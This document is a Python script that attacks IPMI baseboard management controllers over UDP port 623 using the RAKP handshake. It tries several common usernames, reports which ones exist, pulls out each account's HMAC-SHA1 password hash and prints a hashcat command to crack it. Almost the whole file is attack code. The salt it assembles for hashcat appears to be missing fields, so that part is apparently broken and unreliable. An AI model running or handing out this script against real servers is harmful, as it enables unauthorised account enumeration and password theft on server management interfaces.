import socket, binascii, os, time, struct

target = "10.0.0.5"
port = 623

def send_recv(data, timeout=20):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    s.sendto(data, (target, port))
    try:
        r, _ = s.recvfrom(8192)
        return r
    finally:
        s.close()

# Test each user with detailed response analysis
for username in [b"admin", b"root", b"ADMIN", b"", b"Administrator"]:
    uname_display = username.decode() if username else "(anonymous)"
    print(f"\n{'='*65}")
    print(f"  Testing user: '{uname_display}'")
    print(f"{'='*65}")

    try:
        # Step 1: Open Session
        open_sess = bytes([
            0x06, 0x00, 0xff, 0x07,
            0x06, 0x10,
            0x00, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x00, 0x00,
            0x00,  # tag
            0x00, 0x00, 0x04,  # max priv admin
            0x01, 0x00, 0x00, 0x00,  # console session ID
            # RAKP-HMAC-SHA1
            0x00, 0x00, 0x00, 0x08,
            0x01, 0x00, 0x00, 0x00,
            # HMAC-SHA1-96
            0x01, 0x00, 0x00, 0x08,
            0x01, 0x00, 0x00, 0x00,
            # AES-CBC-128
            0x02, 0x00, 0x00, 0x08,
            0x01, 0x00, 0x00, 0x00,
        ])

        r1 = send_recv(open_sess)
        print(f"  Open Session Response ({len(r1)} bytes):")
        print(f"    Hex: {binascii.hexlify(r1).decode()}")

        # Parse Open Session Response
        if r1[5] != 0x11:
            print(f"    Not an Open Session Response (type=0x{r1[5]:02x})")
            continue

        # The response structure varies - dump all bytes
        for i, b in enumerate(r1):
            label = ""
            if i == 12: label = " <- status/tag"
            if i == 14: label = " <- status code"
            if i >= 16 and i < 20: label = " <- managed SID"
            print(f"    [{i:2d}] 0x{b:02x} ({b:3d}){label}")

        # Try different offsets for managed session ID
        if len(r1) >= 20:
            managed_sid = r1[16:20]
        elif len(r1) >= 17:
            managed_sid = r1[12:16]
        else:
            managed_sid = b'\x01\x00\x00\x00'

        print(f"    Managed SID: {binascii.hexlify(managed_sid).decode()}")

        time.sleep(1)

        # Step 2: RAKP Message 1
        console_random = os.urandom(16)
        console_sid = b'\x01\x00\x00\x00'

        rakp1 = bytearray([
            0x06, 0x00, 0xff, 0x07,  # RMCP
            0x06,                     # RMCP+
            0x12,                     # RAKP Msg 1
            0x00, 0x00, 0x00, 0x00,  # seq
            0x00, 0x00, 0x00, 0x00,  # session ID
            0x00,                     # tag
            0x00, 0x00, 0x00,        # reserved
        ])
        rakp1 += managed_sid         # 4 bytes
        rakp1 += console_random      # 16 bytes
        rakp1 += bytes([0x04])       # max priv admin
        rakp1 += bytes([0x00, 0x00]) # reserved
        rakp1 += bytes([len(username)])  # username len
        rakp1 += username

        r2 = send_recv(bytes(rakp1))
        print(f"\n  RAKP Msg 2 Response ({len(r2)} bytes):")
        print(f"    Hex: {binascii.hexlify(r2).decode()}")

        # Dump all bytes with labels
        for i, b in enumerate(r2):
            label = ""
            if i == 5: label = " <- payload type"
            if i == 12: label = " <- status code"
            if i >= 16 and i < 20: label = " <- console SID"
            if i >= 24 and i < 40: label = " <- GUID"
            if i >= 40 and i < 56: label = " <- BMC random"
            if i >= 56: label = " <- HMAC hash"
            print(f"    [{i:2d}] 0x{b:02x} ({b:3d}){label}")

        if len(r2) > 12:
            status = r2[12]
            status_codes = {
                0x00: "SUCCESS",
                0x01: "Insufficient resources",
                0x02: "Invalid session ID",
                0x0d: "Unauthorized name",
                0x0e: "Unauthorized GUID",
                0x0f: "Invalid integrity check",
                0x11: "Invalid confidentiality",
                0x12: "No cipher suite match",
                0x13: "Illegal parameter",
            }
            print(f"\n  Status: 0x{status:02x} = {status_codes.get(status, 'Unknown')}")

            if status == 0x00:
                print(f"  *** USER '{uname_display}' EXISTS ***")

                if len(r2) >= 40:
                    guid = r2[24:40]
                    print(f"  GUID: {binascii.hexlify(guid).decode()}")

                if len(r2) >= 56:
                    bmc_random = r2[40:56]
                    print(f"  BMC Random: {binascii.hexlify(bmc_random).decode()}")

                if len(r2) > 56:
                    hmac_data = r2[56:]
                    print(f"  HMAC-SHA1 ({len(hmac_data)} bytes): {binascii.hexlify(hmac_data).decode()}")
                    print(f"\n  *** PASSWORD HASH EXTRACTED ***")
                    print(f"  Hashcat command:")
                    salt = binascii.hexlify(managed_sid + console_random + guid).decode()
                    h = binascii.hexlify(hmac_data).decode()
                    print(f"    hashcat -m 7300 '{salt}:{h}' wordlist.txt")
                else:
                    print(f"  Response too short for hash ({len(r2)} bytes, need >56)")

    except socket.timeout:
        print(f"  TIMEOUT for user '{uname_display}'")
    except Exception as e:
        print(f"  ERROR: {e}")

    time.sleep(2)

print(f"\n{'='*65}")
print(f"  DONE")
print(f"{'='*65}")
